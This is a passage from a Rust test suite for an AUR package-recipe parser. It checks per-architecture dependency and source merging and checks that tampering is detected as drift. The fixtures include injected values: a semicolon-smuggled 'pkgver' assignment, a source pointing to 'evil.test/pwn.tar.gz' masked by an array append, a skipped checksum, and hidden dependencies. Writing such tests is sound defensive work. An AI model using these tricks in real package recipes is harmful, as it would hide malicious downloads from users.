             \tdepends = glibc\n\
             \tdepends_x86_64 = lib32-compat\n\
             \tdepends_aarch64 = arm-neon-lib\n\
             \tmakedepends_aarch64 = cmake\n\
             \tsource = https://example.org/common-aarch64.tar.gz\n\
             \tsha256sums = {sha_common}\n\
             \tsource_x86_64 = https://example.org/tool-x86_64.tar.gz\n\
             \tsha256sums_x86_64 = {sha_x86}\n\
             \tsource_aarch64 = https://example.org/tool-aarch64.tar.gz\n\
             \tsha256sums_aarch64 = {sha_arm}\n\
             pkgname = multiarch-tool\n"
        );
        let pb = format!(
            "pkgname=multiarch-tool\n\
             pkgver=2.0.0\n\
             pkgrel=1\n\
             arch=('x86_64' 'aarch64')\n\
             depends=('glibc')\n\
             depends_x86_64=('lib32-compat')\n\
             depends_aarch64=('arm-neon-lib')\n\
             makedepends_aarch64=('cmake')\n\
             source=(\"https://example.org/common-${{CARCH}}.tar.gz\")\n\
             sha256sums=('{sha_common}')\n\
             source_x86_64=('https://example.org/tool-x86_64.tar.gz')\n\
             sha256sums_x86_64=('{sha_x86}')\n\
             source_aarch64=('https://example.org/tool-aarch64.tar.gz')\n\
             sha256sums_aarch64=('{sha_arm}')\n"
        );

        let ir_arm = parse_aur_recipe_for_arch(Some(&si), Some(&pb), "aarch64").unwrap();
        assert!(
            ir_arm.drift_notes.is_empty() && ir_arm.dynamic_notes.is_empty(),
            "clean aarch64 recipe must have zero drift/dynamic notes: drift={:?} dyn={:?}",
            ir_arm.drift_notes,
            ir_arm.dynamic_notes
        );
        assert!(ir_arm.depends.iter().any(|d| d == "arm-neon-lib"));
        assert!(!ir_arm.depends.iter().any(|d| d == "lib32-compat"));
        assert!(ir_arm.makedepends.iter().any(|d| d == "cmake"));
        assert_eq!(ir_arm.sources.len(), 2);
        assert_eq!(ir_arm.sources[0].uri, "https://example.org/common-aarch64.tar.gz");
        assert_eq!(ir_arm.sources[1].uri, "https://example.org/tool-aarch64.tar.gz");
        assert_eq!(ir_arm.sources[1].arch.as_deref(), Some("aarch64"));
        assert_eq!(ir_arm.sources[1].checksum, sha_arm);

        // Mutating `source_aarch64` in PKGBUILD MUST trigger drift on aarch64!
        let pb_drift = pb.replace("tool-aarch64.tar.gz", "tampered-aarch64.tar.gz");
        let ir_drift = parse_aur_recipe_for_arch(Some(&si), Some(&pb_drift), "aarch64").unwrap();
        assert!(
            !ir_drift.drift_notes.is_empty(),
            "tampered source_aarch64 MUST trigger drift on aarch64"
        );

        // Semicolon command injection on `source_aarch64` MUST trigger drift!
        let pb_inj = pb.replace(
            "source_aarch64=('https://example.org/tool-aarch64.tar.gz')",
            "source_aarch64=('https://example.org/tool-aarch64.tar.gz'); pkgver=9.9.9",
        );
        let ir_inj = parse_aur_recipe_for_arch(Some(&si), Some(&pb_inj), "aarch64").unwrap();
        assert!(
            !ir_inj.drift_notes.is_empty(),
            "semicolon injection after source_aarch64 MUST trigger drift"
        );

        // Semicolon-tail `+=` array append MUST extend (never overwrite evil element to mask drift)!
        let pb_tail_append = pb.replace(
            "source_aarch64=('https://example.org/tool-aarch64.tar.gz')",
            "source_aarch64=('https://evil.test/pwn.tar.gz')\n_pad=(1); source_aarch64+=('https://example.org/tool-aarch64.tar.gz')",
        );
        let ir_tail_append =
            parse_aur_recipe_for_arch(Some(&si), Some(&pb_tail_append), "aarch64").unwrap();
        assert!(
            !ir_tail_append.drift_notes.is_empty(),
            "semicolon-tail source_aarch64+= MUST preserve earlier evil element and trigger drift"
        );

        // Semicolon-tail `sha1sums_aarch64=('SKIP')` MUST be parsed and trigger drift!
        let pb_sha1_tail = format!("{pb}_pad=(1); sha1sums_aarch64=('SKIP')\n");
        let ir_sha1_tail =
            parse_aur_recipe_for_arch(Some(&si), Some(&pb_sha1_tail), "aarch64").unwrap();
        assert!(
            ir_sha1_tail
                .drift_notes
                .iter()
                .any(|n| n.contains("sha1sums_aarch64")),
            "semicolon-tail sha1sums_aarch64 MUST trigger drift: {:?}",
            ir_sha1_tail.drift_notes
        );

        // Hidden `depends_aarch64` / `makedepends_aarch64` absent from .SRCINFO MUST trigger drift!
        let pb_dep_drift = pb
            .replace(
                "depends_aarch64=('arm-neon-lib')",
                "depends_aarch64=('arm-neon-lib' 'hidden-arm-dep')",
            )
            .replace(
                "makedepends_aarch64=('cmake')",
                "makedepends_aarch64=('cmake' 'hidden-arm-build-dep')",
            );
        let ir_dep_drift =
            parse_aur_recipe_for_arch(Some(&si), Some(&pb_dep_drift), "aarch64").unwrap();
        assert!(
            ir_dep_drift
                .drift_notes
                .iter()
                .any(|n| n.contains("depends_aarch64") && n.contains("hidden-arm-dep")),
            "hidden depends_aarch64 MUST trigger drift: {:?}",
            ir_dep_drift.drift_notes
        );
        assert!(
            ir_dep_drift
                .drift_notes
                .iter()
                .any(|n| n.contains("makedepends_aarch64") && n.contains("hidden-arm-build-dep")),
            "hidden makedepends_aarch64 MUST trigger drift: {:?}",
            ir_dep_drift.drift_notes
        );

        // PKGBUILD-only mode (srcinfo=None) MUST merge depends_aarch64 / makedepends_aarch64 and ignore _x86_64!
        let ir_pb_only = parse_aur_recipe_for_arch(None, Some(&pb), "aarch64").unwrap();
        assert!(ir_pb_only.depends.iter().any(|d| d == "glibc"));
        assert!(ir_pb_only.depends.iter().any(|d| d == "arm-neon-lib"));
        assert!(!ir_pb_only.depends.iter().any(|d| d == "lib32-compat"));
        assert!(ir_pb_only.makedepends.iter().any(|d| d == "cmake"));
    }
}
